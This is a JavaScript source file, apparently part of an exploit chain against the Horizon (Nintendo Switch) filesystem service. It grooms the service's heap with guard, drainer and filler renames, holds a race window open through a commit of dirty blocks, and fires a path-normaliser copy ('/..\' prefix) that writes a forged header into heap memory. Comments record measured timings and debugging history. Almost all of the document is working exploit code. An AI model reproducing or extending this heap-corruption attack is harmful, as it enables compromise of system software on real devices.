 * request packet is good for exactly one send -- the service writes its reply back into the
 * same buffer, so the second send of a packet is malformed and answers 0x25a0b. The frame
 * measured w1=0x0 wN=0x25a0b, one real write out of 56. Every send therefore restores its
 * request from this table first, the same way a relaunched worker restores its frame from the
 * backup, and the offset word is baked into each entry instead of patched at send time.
 */
const COMMIT_BLOCKS = 64;
const COMMIT_TEMPLATE_STRIDE = 0x80;
const COMMIT_REQUEST_BYTES = COMMIT_TEMPLATE_STRIDE * COMMIT_BLOCKS;

/*
 * The commit's frame steps. The frame stores every step's return value, so the commit is timed
 * from the inside instead of from the payload's polling slice. The tick pair brackets the 56
 * writes and the cmd 10, so the hold reads as the whole sequence; the other indexes are derived
 * from the built steps and carried on the commit object rather than hardcoded.
 */

/* Set right before a guard's send, so "not finished" and "not started" stay distinct. */
const START_GUARD_BASE = 0x590;
/* Raised by each guard just before its send, so the payload can see all four in flight. */
const GATE_GUARD_LAUNCHED_BASE = 0x5c0;
/*
 * The payload raises this once those four bytes read 1, and the trigger waits on it. The trigger
 * cannot wait on the guard bytes themselves: F_WaitForAddress is an event wait, it returns when
 * the address changes, not when it already holds the value. The trigger starts after the guards,
 * so by then all four are set and it would block until its 5 s timeout (measured 2026-12-07).
 */
const FIRE_GATE = 0x5e0;
/* Poll step and bound for the guard launch bytes: 20 us, so the copy leaves that soon after. */
const FIRE_POLL_NS = 20000n;
/*
 * 400 slices, nominal 8 ms. The 4000 that replaced 100 on 2026-12-11 was only ever meant to
 * separate "the worker is late" from "the worker never registers", and WAVE-34 retired the
 * question: the launch byte was being read at the wrong address, the worker was always fine.
 * One slice measures ~190 us rather than the nominal 20, so this budget is around 76 ms.
 */
const FIRE_POLL_SLICES = 400;
/*
 * The pad: one CreateFile, a write, so it parks behind the commit's writes like a rename but
 * takes a single path chunk. Two guards hold the four chunks the head class-42 slab still has
 * free; the pad's fifth is what makes the trigger's request the one that carves, and where
 * that carve lands is the question the readback answers.
 */
const GATE_PAD_RELEASE = 0x600;
const START_PAD = 0x608;
const DONE_PAD = 0x610;
const PAD_SEND_STEP = 2;
const PAD_LEAD_NS = 50000n;
/*
 * The drainer signals, one release gate plus three byte ranges: started, done (copied by the
 * trigger after its copy, like the guards') and launched (set just before the send, which the
 * payload polls before it releases the guards).
 */
const GATE_DRAINER_RELEASE = 0x3f0;
const DRAIN_START_BASE = 0x620;
const DRAIN_DONE_BASE = 0x660;
const GATE_DRAINER_LAUNCHED_BASE = 0x6a0;
/*
 * Where a handler says it has *reached* its gate, before waiting on it. The main thread polls
 * these before it opens the release gate, which turns the blind WAVE_SETTLE_NS sleep into a
 * proof of state: `waveWait` blocks, so a mark here means the open will reach that worker.
 * Eight slots from 0x700, past the last launch byte at 0x6c0, inside the same 0x1000 page the
 * attempt already memset. The drainer that missed its launch on 2026-12-11 08:40 and froze the
 * console was waiting on exactly this guarantee.
 */
const GATE_PARKED_BASE = 0x700;
const WAVE_SETTLE_NS = 2000000n;
/*
 * The reference's releaseSettleDelayNs, in milliseconds, spent by yielding to the game loop
 * rather than sleeping the thread. Measured: a kernel sleep of 8 ms leaves the counter at
 * exactly the same value, while yielding for 5 ms let the 0x1000 appear. The wait is followed
 * by a second, identical one as a control, so a rise caused by the game's own churn cannot be
 * mistaken for our page coming back.
 */
const RELEASE_SETTLE_MS = 40;
const RELEASE_CONTROL_MS = 20;
const WAVE_SLICE_NS = 200000n;
const WAVE_SLICES = 400;
/* Two class-42 chunks per rename. The probe measured 0x640 for one, the model says 0x660. */
/* A fresh class-42 slab costs its whole page, which no chunk reading can see through. */
/* The band the payload accepts: the four chunks, plus the accounting request's own noise. */
/*
 * Two signatures, both meaningful, so the gate accepts either.
 *
 * An existing path slab charges its chunks only: four of them are 0xCC0, and the request's own
 * transient moves that between 0xBC0 and 0xE00. A slab carved inside the window charges its
 * page as well: 0x1000 + 0xCC0 = 0x1CC0, and measured anywhere from 0x16C0 to 0x1D20 as the
 * commit's buffer churn shifts underneath. Neither window admits a three-chunk dose (0x990)
 * nor an untouched page, and the commit's own 32 KiB transient is far above both.
 */
/*
 * One band, and it requires a page carve: 0x16c0 is a page plus one rename's chunks plus a
 * transient, 0x1d20 a page plus four chunks plus one. Four chunks without a page (0xCC0) means
 * the trigger's scratch sits in an old slab, where the aim cannot reach the array, so
 * firing there spends a run for nothing. The band does not create determinism; it declines the
 * runs where the state is already known to be wrong.
 */
const GATE_BANDS = [[0x1500, 0x2100]];

function waveWait(address) {
    return {fn: F_WaitForAddress, args: [address, 0n, 1n, 5000000000n]};
}

function waveSleep(ns) {
    return {fn: F_Sleep, args: [BigInt(ns), 0n, 0n, 0n]};
}

function waveSend(packet) {
    return {fn: IPC_SEND_DISPATCHER, args: [0n, packet, 0x1000n, 0n]};
}

/* Samples the system tick, so a send can be timed from inside its own frame. */
function waveTick() {
    return {fn: F_Tick, args: [0n, 0n, 0n, 0n]};
}


function waveMarkDone(address) {
    return {fn: GADGET_MEMSET, args: [address, 1n, 1n, 0n]};
}

/*
 * The fork's guard request, in the shape the production wave sends from a raw thread: two
 * 0x301 X descriptors and a CMIF context, which is what a type-4 send needs to come back.
 * `buildDomainRenamePacket` on the other side boxes the same request in a domain header; both
 * forms charge 0x640 for one rename when measured inline, so the dose does not depend on it.
 */
function buildGuardPacket(packet, source, destination, sourceBytes = PATH_BYTES,
                          destinationBytes = PATH_BYTES) {
    prepPacket(packet, (4 | (2 << 16)) >>> 0, 8, [[32, CMIF_MAGIC], [40, RENAME_CMD]]);
    writeXDesc(packet, 8, source, sourceBytes);
    writeXDesc(packet, 16, destination, destinationBytes, 1);
    applyCmifContext(packet, 9);
}

/*
 * The memory report, sent on a direct session: no CMIF context token, unlike the fork, whose
 * accounting request travels on its domain root. Sending it on the save clone answers 0x7 and
 * leaves the trigger's own send broken.
 */
function buildCounterPacket(packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, MEMORY_REPORT_CMD]]);
}

/*
 * The trigger: GetEntryType with one 0x351 path, the request whose copy lands in the fifth
 * chunk of P when the four guard chunks are still live. Same flat form and context as the
 * guards, because it is sent from a raw worker too.
 */
function buildTriggerPacket(packet, source, length) {
    prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, CMIF_MAGIC], [24, GETENTRY_CMD]]);
    writeXDesc(packet, 8, source, length);
    applyCmifContext(packet, 9);
}

/*
 * The copy plan, taken from the production wave: nulWrites splits the header into one request
 * per zero byte, longest first, and configurePayload puts the filler, the `/..\` prefix, the
 * step bytes at the marker and the NUL that terminates the copy right after them. Each request
 * therefore copies exactly up to its own NUL, which is what writes the zero.
 */
function buildTriggerWrites(packet, source, templates, replies) {
    const steps = [];
    let index = 0;

    for (const step of nulWrites(TRIGGER_ALIAS_PREFIX)) {
        const terminator = TRIGGER_AIM + step.bytes.length;

        steps.push({fn: GADGET_MEMCPY,
            args: [packet, templates + BigInt(index * TRIGGER_TEMPLATE_STRIDE),
                BigInt(TRIGGER_TEMPLATE_STRIDE), 0n]});
        steps.push({fn: F_SignalToAddress,
            args: [source + BigInt(terminator), 0n, 1n, 0n]});
        steps.push(waveSend(packet));

        /*
         * The seven copies share one packet, so each reply overwrites the last and only the
         * final one survives. Copy the reply's CMIF header out right after its own send: the
         * HIPC word pair at +0 is identical for every reply that came back, while the result
         * at +0x18 says whether the service processed this path. A slot that still holds the
         * request's command word means that copy never got a reply at all.
         */
        steps.push({fn: GADGET_MEMCPY,
            args: [replies + BigInt(index * WRITE_REPLY_BYTES), packet + 0x10n,
                BigInt(WRITE_REPLY_BYTES), 0n]});
        index++;
    }

    return steps;
}

/*
 * IFile::Write of one byte through a map alias, the shape ipcWriteFileChecked uses and the one
 * the fork dirties its commit blocks with. A write option of zero leaves the block dirty
 * without forcing a flush, which is what makes the later commit hold the mutex.
 */
function buildWritePacket(packet, source, offset, size) {
    const addrLow = Number(source & 0xFFFFFFFFn);
    const bWord2 = 1 |
        (Number((source >> 36n) & 0x7n) << 2) |
        (Number((BigInt(size) >> 32n) & 0xFn) << 24) |
        (Number((source >> 32n) & 0xFn) << 28);

    prepPacket(packet, (4 | (1 << 20)) >>> 0, 0x0E, []);
    write32(packet + 0x08n, BigInt(size));
    write32(packet + 0x0Cn, BigInt(addrLow >>> 0));
    write32(packet + 0x10n, BigInt(bWord2 >>> 0));
    write32(packet + 0x20n, 0x49434653n);
    write32(packet + 0x28n, 1n);
    write32(packet + 0x30n, 0n);
    write64(packet + 0x38n, BigInt(offset));
    write64(packet + 0x40n, BigInt(size));
}

function buildCommitPacket(packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, COMMIT_CMD]]);
    /*
     * Token 9, the value the guards and the trigger already use on a clone of this mount. The
     * production stamps 3 on its commit role, which did not answer here: `cmd 10` came back as
     * a malformed reply in 200 us and the save mutex was never held.
     */
    applyCmifContext(packet, 9);
}

/*
 * Build a worker frame once. `sendIndexes` lists the steps that carry a session handle, so
 * the handle slots are known before the frame is launched: a sent worker mutates its own
 * frame, and the pristine copy is what a second launch restores from.
 */
function makeWaveWorker(steps, sendIndexes, scheduling) {
    const built = buildRawFrame(steps);

    const worker = {
        frame: built.frame,
        size: built.size,
        count: built.count,
        scheduling: scheduling,
        backup: allocPage(built.size),
        stack: allocPage(RAW_THREAD_STACK_SIZE),
        handleBuf: allocPage(0x10),
        handleSlots: sendIndexes.map(index =>
            frameArgSlot(built.frame, built.count, index, 0))
    };

    call_rop(GADGET_MEMCPY, worker.backup, worker.frame, BigInt(built.size));

    return worker;
}

/*
 * Pin every worker to the borrowed core. Horizon runs the lowest numeric priority first, so
 * one step per role makes guard0 outrank guard1, which outranks the trigger, the way the
 * production wave orders its slots. `WAVE_ORDERED_PRIORITIES` decides whether that ordering is
 * applied: it is off because it measured worse for the dose, not because it is wrong.
 */
function waveScheduling(base, index) {
    return {priority: base.priority + index * WAVE_PRIORITY_STEP, core: base.core};
}

function launchWaveWorker(worker, handle, role) {
    call_rop(GADGET_MEMCPY, worker.frame, worker.backup, BigInt(worker.size));

    /*
     * A worker can send on more than one session: the trigger reads the counter on the direct
     * session and fires on the save clone. Pass one handle for every send, or one per send.
     */
    worker.handleSlots.forEach((slot, index) => {
        const target = Array.isArray(handle) ? handle[index] : handle;

        write64(slot, BigInt(target));
    });

    const raw = createRawWorker(worker.frame, worker.scheduling,
                                {stack: worker.stack, handleBuf: worker.handleBuf});

    /*
     * createRawWorker reports svcCreateThread's failure in `rc` and leaves `handle` at zero.
     * startRawWorker already refuses to start such a worker, but the caller counted the object
     * as launched -- `active` only filters nulls -- so an attempt could open a gate for a thread
     * that does not exist and then wait on a reply that never comes (WAVE-31). The core's own
     * orchestration checks `rc` for the same reason; this path did not. Return null so the
     * caller's count sees the shortfall, and log the code so the failure has a name.
     */
    if (raw.rc !== 0) {
        note("Wave worker not created: role=" + (role || "?") + " rc=0x" + raw.rc.toString(16));
        return null;
    }

    const startRc = startRawWorker(raw);

    if (startRc !== 0) {
        note("Wave worker not started: role=" + (role || "?") + " rc=0x" + startRc.toString(16));
        return null;
    }

    return raw;
}

/*
 * Count how many of one role's launch bytes are set. The payload polls these from its own
 * memory, so the loop costs the file system nothing.
 */
function countLaunched(signal, base, count) {
    let launched = 0;

    for (let index = 0; index < count; index++) {
        if (Number(read8(signal + BigInt(base + index * 8))) & 0xff) {
            launched++;
        }
    }

    return launched;
}

/* The armed drainers a composition needs: its long drainers first, then the short one. */
function selectDrainers(drainers, plan) {
    const longDrainers = drainers.filter(drainer => !drainer.short)
        .slice(0, plan.longDrainers);
    let shortDrainers = [];

    if (plan.shortDrainers > 0) {
        shortDrainers = drainers.filter(drainer => drainer.short)
            .slice(0, plan.shortDrainers);
    }

    return longDrainers.concat(shortDrainers);
}

/*
 * Everything the wave needs. The frames, stacks and packets are payload-side pages, so the FS
 * heap never sees them; the session clones are not free there, each costs 0x1c0, which is why
 * they are all taken before the pipeline shapes anything rather than inside the window.
 */
function preparePlacementWave(readerSession) {
    const mount = getMountHandle("save");

    if (!mount) {
        return failure("mount", "the save mount is unavailable");
    }

    const scheduling = borrowThreadScheduling();

    if (!scheduling) {
        return failure("scheduling", "could not borrow raw thread scheduling");
    }

    /* Same bound as the production wave: every role needs a priority above 63 to sit on. */
    const lastPriority = scheduling.priority + WAVE_PRIORITY_STEP;

    if (lastPriority > 63) {
        return failure("priority", "base=" + scheduling.priority + "; need=" + lastPriority);
    }

    const signal = allocPage(0x1000);

    call_rop(GADGET_MEMSET, signal, 0n, 0x1000n);

    const guards = [];

    for (let index = 0; index < WAVE_GUARDS; index++) {
        /* One stands in for a handle the wave clones just before it launches the guard. */
        const handle = index < GUARDS_CLONED_EARLY
            ? cloneObject(mount.handle, mount.objId) : 1;
        const source = allocPage(PATH_BYTES + 0x100);
        const destination = allocPage(PATH_BYTES + 0x100);
        const packet = allocPage(0x2000);
        const path = normalizedPath(WAVE_DIR + "/absent" + index, PATH_CHARS);

        if (!handle || !source || !destination || !packet) {
            if (handle) {
                closeHandle(handle);
            }

            guards.forEach(guard => closeHandle(guard.handle));
            return failure("setup", "guard " + index + " could not be allocated");
        }

        writeStr(source, path);
        writeStr(destination, path.slice(0, -1) + "x");
        buildGuardPacket(packet, source, destination);

        const started = signal + BigInt(START_GUARD_BASE + index * 8);
        const done = signal + BigInt(DONE_GUARD_BASE + index * 8);
        const parked = signal + BigInt(GATE_PARKED_BASE + index * 8);
        const worker = makeWaveWorker([
            waveMarkDone(parked),
            waveWait(signal + BigInt(GATE_GROUP_RELEASED)),
            waveSleep(GUARD_DELAYS_NS[index]),
            waveMarkDone(started),
            waveMarkDone(signal + BigInt(GATE_GUARD_LAUNCHED_BASE + index * 8)),
            waveSend(packet),
            waveMarkDone(done),
            /* The handler's completion, sampled in this frame's own clock: the tick runs
             * right after the rename's reply, so the sweep line can place every guard
             * against the commit's write burst and the trigger's copy. */
            waveTick()
        ], [5], waveScheduling(scheduling, GUARD_PRIORITY_BASE + index));

        guards.push({index, handle, source, destination, packet, started, done, parked, worker,
            tickDone: 7});
    }

    /*
     * The drainers. Long drainers run the same 0x301 rename the guards do, so each holds two
     * class-42 chunks for the length of its handler. The last one is short: its destination
     * path stays below 0x2FF, so that copy falls in class 41 and the rename takes a single
     * class-42 chunk. The clones are deferred to wave time (handle = 1 placeholder), the same
     * way the late guards work: six domain objects held across the construction overflow the
     * domain table and kill the mix, but after the mix the slots are free.
     */
    const drainers = [];

    for (let index = 0; index < WAVE_MAX_DRAINERS; index++) {
        const short = index === WAVE_MAX_DRAINERS - 1;
        const handle = 1;
        const source = allocPage(DRAINER_PATH_BYTES + 0x100);
        const destination = allocPage(DRAINER_PATH_BYTES + 0x100);
        const packet = allocPage(0x2000);
        const path = normalizedPath(WAVE_DIR + "/drain" + index, PATH_CHARS);

        if (!source || !destination || !packet) {
            drainers.forEach(drainer => {
                if (drainer.handle !== 1) {
                    closeHandle(drainer.handle);
                }
            });
            guards.forEach(guard => closeHandle(guard.handle));
            return failure("setup", "drainer " + index + " could not be allocated");
        }

        writeStr(source, path);

        if (short) {
            writeStr(destination, normalizedPath("/drain", DRAINER_SHORT_DEST_BYTES - 1));
        } else {
            writeStr(destination, path.slice(0, -1) + "x");
        }

        const sourceBytes = DRAINER_PATH_BYTES;
        const destinationBytes = short ? DRAINER_SHORT_DEST_BYTES : DRAINER_PATH_BYTES;

        buildGuardPacket(packet, source, destination, sourceBytes, destinationBytes);

        const started = signal + BigInt(DRAIN_START_BASE + index * 8);
        /*
         * The launch byte's own address, carried on the object. The poll used to read the first
         * `count` slots of the base instead, which only works while the selected drainers are a
         * contiguous prefix. They are not: the composition picks the short drainer (index 3) at
         * odd f, so the byte was written at 0x6b8 and read at 0x6a0, and the attempt was declared
         * unarmed while the worker was fine (2026-12-11, idx=3 launchedAddr=0x6b8, parked=1
         * started=1 done=1). Every "a worker never armed" reading before that day is suspect.
         */
        const launched = signal + BigInt(GATE_DRAINER_LAUNCHED_BASE + index * 8);
        const done = signal + BigInt(DRAIN_DONE_BASE + index * 8);
        const parked = signal + BigInt(GATE_PARKED_BASE + (WAVE_MAX_DRAINERS + index) * 8);
        const worker = makeWaveWorker([
            waveMarkDone(parked),
            waveWait(signal + BigInt(GATE_DRAINER_RELEASE)),
            waveSleep(DRAIN_STEP_NS * BigInt(index)),
            waveMarkDone(started),
            waveMarkDone(launched),
            waveSend(packet),
            waveMarkDone(done),
            /* Same completion tick as the guards: the drainers launch first, so their
             * handlers have the longest window to complete before the trigger's copy --
             * the tick is what says whether the f this drainer was meant to spend survived
             * the choreography or went back to the free list. */
            waveTick()
        ], [5], waveScheduling(scheduling, GUARD_PRIORITY_BASE + index));

        drainers.push({index, short, handle, source, destination, packet, sourceBytes,
            destinationBytes, started, done, parked, launched, worker, tickDone: 7});
    }

    /*
     * The readback needs a storage handle, not a domain object id: the targets live in
     * the arena's domain table, and ipcStorageRead sends on a session. This one costs 0x1B30
     * in the FS heap, so it is opened before the pipeline shapes anything.
     */
    const candidate = openContentStorage(readerSession);

    if (!candidate) {
        drainers.forEach(drainer => closeHandle(drainer.handle));
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("setup", "the readback storage could not be opened");
    }

    /*
     * The commit's own session, scratch directory and dirty file. Eight of the 64 dirty
     * blocks are written here, in the ordinary phase, so their block cache is part of the
     * heap the pipeline builds on; the commit worker writes the other 56 inside the wave,
     * where the fork measured the save-wide mutex held for 14.6 ms.
     */
    const commitHandle = RUN_COMMIT ? cloneObject(mount.handle, mount.objId) : 0;
    const commitPacket = RUN_COMMIT ? allocPage(0x2000) : 0;
    /*
     * The one-byte source every dirty write copies, on its own page: each write dirties a
     * distinct 0x4000 block, and it is the block count that holds the mutex, not the bytes.
     */
    const commitSource = RUN_COMMIT ? allocPage(0x1000) : 0;
    let commit = null;

    if (RUN_COMMIT && commitSource) {
        call_rop(GADGET_MEMSET, commitSource, 0x66n, 0x1000n);
    }

    if (RUN_COMMIT && !commitSource) {
        drainers.forEach(drainer => closeHandle(drainer.handle));
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("dirty", "no payload buffer for the dirty writes");
    }

    if (RUN_COMMIT && !commitHandle) {
        drainers.forEach(drainer => closeHandle(drainer.handle));
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("setup", "the commit session could not be cloned");
    }

    let created = 0;
    let armCommit = -1;
    let armCommitMs = -1;
    let commitFile = 0;
    let commitWritePacket = 0;
    let commitRequests = 0;

    if (RUN_COMMIT) {
        ipcDeleteDirectoryRecursively(commitHandle, WAVE_DIR);
        const armStarted = Date.now();
        armCommit = ipcCommit(commitHandle);
        armCommitMs = Date.now() - armStarted;
        ipcCreateDirectory(commitHandle, WAVE_DIR);
        created = ipcCreateFile(commitHandle, COMMIT_PATH, COMMIT_FILE_BYTES);

        /*
         * A previous run leaves its commit file behind, and this one then never arms: the run
         * grooms the whole heap and skips the wave. Remove the stale file and try once more,
         * which is what makes two runs in a row possible without a reboot.
         */
        if (created !== 0) {
            const stale = created;

            const removal = ipcDeleteFileChecked(commitHandle, COMMIT_PATH);
            created = ipcCreateFile(commitHandle, COMMIT_PATH, COMMIT_FILE_BYTES);
            note("Removing the stale commit file: create answered " + hex(stale) + ", delete answered " +
                hex(removal.result) + ", retried create = " + hex(created));
        }

    }

    /*
     * Files whose open will be used to fill the path scratch slab inside the wave. Creating
     * them belongs here, in the ordinary phase, because creating is itself a path operation
     * and would allocate a scratch of its own at the wrong moment.
     */
    /*
     * Fillers for the path scratch slab. Opening a file runs the same 0x301 normaliser a rename
     * does, so these six opens occupy the chunks still free in the existing class-42 slab.
     * Without them the two guard renames take four chunks inside that old slab, the trigger's
     * scratch lands at the ninth chunk of it, and the aim writes into unrelated heap.
     * With them the renames have to carve a fresh page, and the trigger's scratch becomes its
     * fifth chunk -- the only configuration where the aim's law holds.
     */
    const waveFillPaths = [];

    for (let index = 0; index < SCRATCH_FILL; index++) {
        const path = WAVE_DIR + "/fill" + index;

        if (ipcCreateFile(commitHandle, path, 0x10) === 0) {
            waveFillPaths.push(path);
        }
    }

    if (RUN_COMMIT && created !== 0) {
        drainers.forEach(drainer => closeHandle(drainer.handle));
        guards.forEach(guard => closeHandle(guard.handle));
        closeHandle(commitHandle);
        return failure("dirty", "the commit file could not be created (" + hex(created) + ")");
    }

    /*
     * The pad's packet, in the shape ipcCreateFile builds, with the CMIF context a raw worker
     * needs. The file it creates goes away with the wave directory.
     */
    let pad = null;
    let padPacket = 0;
    let padSource = 0;

    if (RUN_COMMIT) {
        padSource = allocPage(PATH_BYTES + 0x100);
        padPacket = allocPage(0x2000);

        if (padSource && padPacket) {
            const padPath = normalizedPath(WAVE_DIR + "/pad", PATH_CHARS);

            writeStr(padSource, padPath);
            prepPacket(padPacket, (4 | (1 << 16)) >>> 0, 0x0c, []);
            writeXDesc(padPacket, 8, padSource, padPath.length + 1);
            write32(padPacket + 0x10n, CMIF_MAGIC);
            write32(padPacket + 0x18n, 0n);
            write32(padPacket + 0x20n, 0n);
            write32(padPacket + 0x24n, 0n);
            write64(padPacket + 0x28n, 0x10n);
            applyCmifContext(padPacket, 9);

            pad = makeWaveWorker([
                waveWait(signal + BigInt(GATE_PAD_RELEASE)),
                waveMarkDone(signal + BigInt(START_PAD)),
                waveSend(padPacket),
                waveMarkDone(signal + BigInt(DONE_PAD))
            ], [PAD_SEND_STEP], waveScheduling(scheduling, 0));
        }
    }

    /*
     * The dirty file's handle, plus the eight arm writes that pre-warm the block cache before
     * the shaping touches anything. The wave's 56 writes and the cmd 10 go through the same
     * handle from the commit worker's frame.
     */
    if (RUN_COMMIT && created === 0) {
        commitFile = ipcOpenFile(commitHandle, COMMIT_PATH, 3);
        commitWritePacket = allocPage(0x2000);
        commitRequests = allocPage(COMMIT_REQUEST_BYTES);

        if (commitFile && commitWritePacket && commitRequests) {
            /*
             * Build the table, then use it for the arm writes too: with 64 entries the first
             * eight cover the pre-warm and the rest cover the wave, so one loop builds every
             * request the commit will ever send.
             */
            for (let index = 0; index < COMMIT_BLOCKS; index++) {
                buildWritePacket(commitWritePacket, commitSource, index * COMMIT_BLOCK_STRIDE, 1);
                call_rop(GADGET_MEMCPY, commitRequests + BigInt(index * COMMIT_TEMPLATE_STRIDE),
                         commitWritePacket, BigInt(COMMIT_TEMPLATE_STRIDE));
            }

            for (let index = 0; index < COMMIT_ARM_WRITES; index++) {
                call_rop(GADGET_MEMCPY, commitWritePacket,
                         commitRequests + BigInt(index * COMMIT_TEMPLATE_STRIDE),
                         BigInt(COMMIT_TEMPLATE_STRIDE));
                sendIPC(commitFile, commitWritePacket);
            }
        }
    }

    if (RUN_COMMIT && created === 0 && (!commitFile || !commitWritePacket || !commitRequests)) {
        drainers.forEach(drainer => closeHandle(drainer.handle));
        guards.forEach(guard => closeHandle(guard.handle));

        if (commitFile) {
            closeHandle(commitFile);
        }

        closeHandle(commitHandle);
        return failure("setup", "the dirty file could not be opened");
    }

    /*
     * The commit worker: 56 real writes, then cmd 10. Each write restores its request from the
     * table first, so all 56 reach the service and dirty 56 distinct blocks; cmd 10 then
     * flushes them.
     *
     * The launched signal sits BEFORE the write burst, not after it. Parking comes from the
     * request queue that burst builds, not from cmd 10: released at the end of the burst the
     * renames arrive at cmd 10 with eleven workers free and are served before the trigger
     * copies (parked=0/5, launched=84 slices, 2026-07-05). Released at its start they queue
     * behind 56 requests, which is what the fork's wave measures. The two ticks bracket the
     * whole sequence.
     */
    if (RUN_COMMIT && commitFile && commitWritePacket && commitRequests) {
        buildCommitPacket(commitPacket);

        const commitSteps = [
            waveWait(signal + BigInt(GATE_COMMIT_RELEASE)),
            waveMarkDone(signal + BigInt(START_COMMIT)),
            {fn: F_SignalToAddress, args: [signal + BigInt(GATE_COMMIT_LAUNCHED), 1n, 0n, 0x7FFFFFFFn]},
            waveTick()
        ];
        const tickBeforeStep = commitSteps.length - 1;

        for (let index = 0; index < COMMIT_WAVE_WRITES; index++) {
            const request = commitRequests +
                BigInt((COMMIT_ARM_WRITES + index) * COMMIT_TEMPLATE_STRIDE);

            commitSteps.push({fn: GADGET_MEMCPY,
                args: [commitWritePacket, request, BigInt(COMMIT_TEMPLATE_STRIDE), 0n]});
            commitSteps.push(waveSend(commitWritePacket));
        }

        commitSteps.push(waveSend(commitPacket));
        commitSteps.push(waveTick());
        commitSteps.push(waveMarkDone(signal + BigInt(DONE_COMMIT)));

        const commitSends = commitSteps
            .map((step, index) => (step.fn === IPC_SEND_DISPATCHER ? index : -1))
            .filter(index => index >= 0);

        commit = makeWaveWorker(commitSteps, commitSends, waveScheduling(scheduling, 0));
        commit.tickBefore = tickBeforeStep;
        commit.tickAfter = commitSteps.length - 2;
        commit.sendStep = commitSteps.length - 3;
        commit.writeFirst = commitSends[0];
        commit.writeLast = commitSends[Math.max(0, commitSends.length - 2)];
        commit.sendHandles = commitSends.map(index =>
            index === commit.sendStep ? commitHandle : commitFile);
    }

    const triggerPacket = allocPage(0x2000);
    const triggerSource = allocPage(TRIGGER_PATH_BYTES + 0x100);
    const triggerHandle = cloneObject(mount.handle, mount.objId);

    if (!triggerHandle) {
        drainers.forEach(drainer => closeHandle(drainer.handle));
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("setup", "the trigger session could not be cloned");
    }

    /*
     * Same shape as the fork: the `..\` prefix picks the normaliser branch that copies the
     * path, the body is filler, and the forged header is written at `TRIGGER_AIM` inside the
     * buffer. For now the tail is a recognisable marker, because the header content is the
     * last thing the port needs and the readback tells whether it landed.
     */
    /*
     * Same bytes configurePayload writes: 0x42 filler, the `/..\` prefix that selects the
     * copying branch, and the header at the marker with a zero standing in as 0x42.
     */
    writeStr(triggerSource, "/..\\" + "B".repeat(TRIGGER_PATH_BYTES - 6));

    for (let index = 0; index < TRIGGER_ALIAS_PREFIX.length; index++) {
        const byte = TRIGGER_ALIAS_PREFIX[index] || 0x42;

        write8(triggerSource + BigInt(TRIGGER_AIM + index), BigInt(byte));
    }

    /*
     * One immutable request per nul-write segment, built here and stored in a template table:
     * a request packet carries its service reply after one send, so the frame restores each
     * request from its table before sending it. The single-packet form delivered exactly one
     * request out of seven (trig=0x0,0x25a0b x6, measured 2026-12-08) and the forged header
     * kept its 0x42 filler where it needs zeros. Each template bakes its segment's descriptor
     * length, so the frame only writes the segment's terminating NUL in the path buffer.
     */
    const triggerCopies = nulWrites(TRIGGER_ALIAS_PREFIX);
    const triggerTemplates = allocPage(triggerCopies.length * TRIGGER_TEMPLATE_STRIDE);
    const triggerHeaderBytes = TRIGGER_ALIAS_PREFIX.length;
    const triggerHeaderTemplate = allocPage(triggerHeaderBytes);

    for (let index = 0; index < triggerCopies.length; index++) {
        const terminator = TRIGGER_AIM + triggerCopies[index].bytes.length;

        buildTriggerPacket(triggerPacket, triggerSource, terminator + 1);
        call_rop(GADGET_MEMCPY, triggerTemplates + BigInt(index * TRIGGER_TEMPLATE_STRIDE),
                 triggerPacket, BigInt(TRIGGER_TEMPLATE_STRIDE));
    }

    /*
     * The armed header state -- 0x42 at every zero position, no segment NULs -- kept for the
     * per-attempt restore: the first segment copies past every NUL the previous attempt left,
     * and an embedded NUL would truncate that copy short of the array.
     */
    call_rop(GADGET_MEMCPY, triggerHeaderTemplate,
             triggerSource + BigInt(TRIGGER_AIM), BigInt(triggerHeaderBytes));

    /*
     * The shot comes first and the counter reads follow it. Reading before the shot put a full
     * payload round trip inside the window: once parked requests saturate the service's
     * handler pool, cmd 1009 waits for a free thread and the reads took 3.6 ms instead of 0.4,
     * which left the guards finished before the trigger allocated. Nothing needs those numbers
     * to decide anything: the readback is the verdict.
     */
    const accounting = [allocPage(0x2000), allocPage(0x2000)];
    const writeReplies = allocPage(0x100);

    accounting.forEach(buffer => buildCounterPacket(buffer));

    /*
     * One extra request in the ordinary phase records where the free counter sits in the reply.
     * Nothing gates on it any more, and the sample stays because the ordinary phase has been
     * measured to the byte with it in place.
     */
    const layoutPacket = allocPage(0x2000);

    buildCounterPacket(layoutPacket);

    const layout = sampleFree(readerSession, layoutPacket);
    const freeOffset = layout.ok ? layout.start + FREE_COUNTER_INDEX * 8 : 0;

    const triggerSteps = [
        waveWait(signal + BigInt(GATE_GROUP_RELEASED)),
        waveWait(signal + BigInt(FIRE_GATE)),
        waveMarkDone(signal + BigInt(START_TRIGGER))
    ];

    triggerSteps.push(...buildTriggerWrites(triggerPacket, triggerSource, triggerTemplates,
                                            writeReplies));

    /*
     * The guard and drainer completion bytes, copied the instant the copy has left: a byte
     * still zero there means that rename was still in the service when the trigger allocated,
     * so its path chunks were live. The counter alone cannot say how many holders were real.
     */
    const parkedBuf = triggerSource + BigInt(TRIGGER_PATH_BYTES + 0x40);

    for (let index = 0; index < WAVE_GUARDS; index++) {
        triggerSteps.push({fn: GADGET_MEMCPY,
            args: [parkedBuf + BigInt(index),
                signal + BigInt(DONE_GUARD_BASE + index * 8), 1n, 0n]});
    }

    for (let index = 0; index < WAVE_MAX_DRAINERS; index++) {
        triggerSteps.push({fn: GADGET_MEMCPY,
            args: [parkedBuf + BigInt(WAVE_GUARDS + index),
                signal + BigInt(DRAIN_DONE_BASE + index * 8), 1n, 0n]});
    }

    /*
     * Two reads after the shot, sampled while the charge still holds the mount: they show the
     * guards' chunks and whatever the trigger's own copy took.
     */
    triggerSteps.push(waveSend(accounting[0]));
    triggerSteps.push(waveSend(accounting[1]));
    triggerSteps.push(waveMarkDone(signal + BigInt(DONE_TRIGGER)));

    /*
     * Every send needs its own handle slot. A send whose slot stays zero asks the kernel to
     * send on handle zero and fails at the transport, which is silent in the log: the packet
     * keeps the previous reply. The header install is seven requests, one per zero byte, so a
     * single slot would have written one of them and left the forged header incomplete. The
     * two accounting reads use the direct session, the seven header writes use the save clone.
     */
